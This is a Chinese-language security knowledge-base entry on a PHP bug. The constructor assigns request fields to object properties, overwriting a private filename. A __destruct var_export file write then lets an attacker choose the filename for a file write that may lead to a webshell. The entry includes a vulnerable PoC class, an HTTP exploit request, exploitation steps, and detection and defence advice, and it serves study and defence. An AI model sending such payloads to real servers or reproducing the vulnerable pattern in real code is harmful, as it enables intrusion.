---
id: web-php-rce-property-overwrite-destruct-var-export-file-write
title: foreach($input as $k=>$v) $this->$k=$v++ 覆盖对象任意属性（含 private），__destruct 把 get_object_vars 用 var_export 写进固定目录+可控文件名
type: scenario
domain: web
path: web/php/rce
technique: dynamic-property-overwrite-destruct-var-export-arbitrary-file-write
tags:
- php
- file-write
- property-overwrite
- destruct
- var-export
- variable-variable
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:55:20+08:00'
  notes: 已对照原文与图片核对动态属性覆盖、__destruct 与 var_export 写文件；写入内容非完整 webshell 未验证
url: /docs/web/php/rce/web-php-rce-property-overwrite-destruct-var-export-file-write/
draft: false
kb_aliases:
- 变量属性覆盖写文件
- $this->$field 覆盖私有属性
- var_export get_object_vars 写文件
- __destruct file_put_contents
---

## 一句话结论

构造函数里对用户数组执行 `foreach ($input as $field => $count) { $this->$field = $count++; }` 时，动态属性赋值会连 private 属性一起覆盖（id 变成攻击者指定的文件名），并可新增任意属性；对象在 `__destruct` 中执行 `file_put_contents(固定目录 . $this->id, var_export(get_object_vars($this), true))`，即把对象属性导出到「固定目录 + 可控文件名」，形成任意文件写入原语（写入内容中的属性值也可部分注入），若目录位于 web 根即可 getshell。

## 原理

- `$this->$field = $value` 对当前对象做动态属性赋值：无论 `$field` 是 `id` 这类已存在的 private 属性，还是任意新名字，都会被创建/覆盖（在类内部作用域执行，不受 private 限制）。
- `$count++` 是后自增，写入的是原始值；值类型来自用户数组（GET/POST 的字符串）。
- `__destruct` 在请求结束对象销毁时触发，`get_object_vars($this)` 返回所有属性（含 private，因为在类作用域内调用），`var_export` 生成 PHP 代码文本，`file_put_contents(EXTERNAL_DIRECTORY.$this->id, ...)` 写入固定目录下的 `$this->id` 文件。
- 攻击者控制文件名（`id=shell.php`）和附加属性的值；值为字符串时 `var_export` 会转义引号，但通过构造可让导出文本的结构/结尾被改变（如注入 `',)\n//`），把文件内容引导成可控的 PHP 语句或注释掉尾部。
- 原文环境写入 `/tmp`，属于可靠的文件写入原语；若 EXTERNAL_DIRECTORY 指向上传/模板/缓存等可执行目录，则直接落地 webshell。

## 触发条件

- 构造函数把整个请求数组遍历赋值到 `$this->属性`。
- 类在析构/其它魔术方法中用属性值拼路径写文件，且路径前缀固定、文件名来自属性。
- 目标目录可写；若需 RCE，目录需可被 Web 解析。

## 利用步骤

1. 确认入口 `new Carrot($_GET)` 形态与过滤逻辑。
2. 提交 `id=shell.php` 覆盖私有 `id`，附加 `shell=',)\n//` 等值改变导出内容。
3. 请求结束后 `/tmp/shell.php`（或目标目录对应文件）被写入，查看内容确认可控。
4. 若目录可执行，将属性值构造为有效 PHP 代码段，访问文件触发。

## PoC

```php
class Carrot {
  const EXTERNAL_DIRECTORY = '/tmp/';
  private $id;
  private $lost = 0;
  public function __construct($input) {
    $this->id = rand(1, 1000);
    foreach ($input as $field => $count) { $this->$field = $count++; }
  }
  public function __destruct() {
    file_put_contents(self::EXTERNAL_DIRECTORY . $this->id,
      var_export(get_object_vars($this), true));
  }
}
new Carrot($_GET);
```

```http
GET /?id=shell.php&shell=%27,)%0a// HTTP/1.1
```

```text
# /tmp/shell.php 内容（属性导出，尾部被 // 注释）
array (
  'id' => 'shell.php',
  'lost' => 0,
  'bought' => 0,
  'shell' => '\',)
//',
)
```

## 变体与关联

- 变体：同类「`extract($_GET)` + 对象属性覆盖」也可覆盖对象/全局变量；`__destruct` 写文件换成 `__wakeup`/`__toString` 同样成立。
- 关联：变量覆盖类卡（`${$k}` 覆盖超全局）、对象注入属性（mass assignment）。
- 边界：使用 `$input` 白名单字段、赋值前 `property_exists` 且禁止 private、或析构路径不可写时失效。

## 检测与防御

- 检测：请求参数名与对象属性名一致且值为文件名/异常字符串；固定目录出现以请求参数命名的文件；源码搜索 `$this->$` 动态赋值与 `__destruct` 写文件。
- 防御：只允许白名单字段赋值（`in_array($field, $allowed, true)`）；使用构造函数显式参数；写文件路径由服务端生成，不拼接用户值；目录不可写/不可执行。
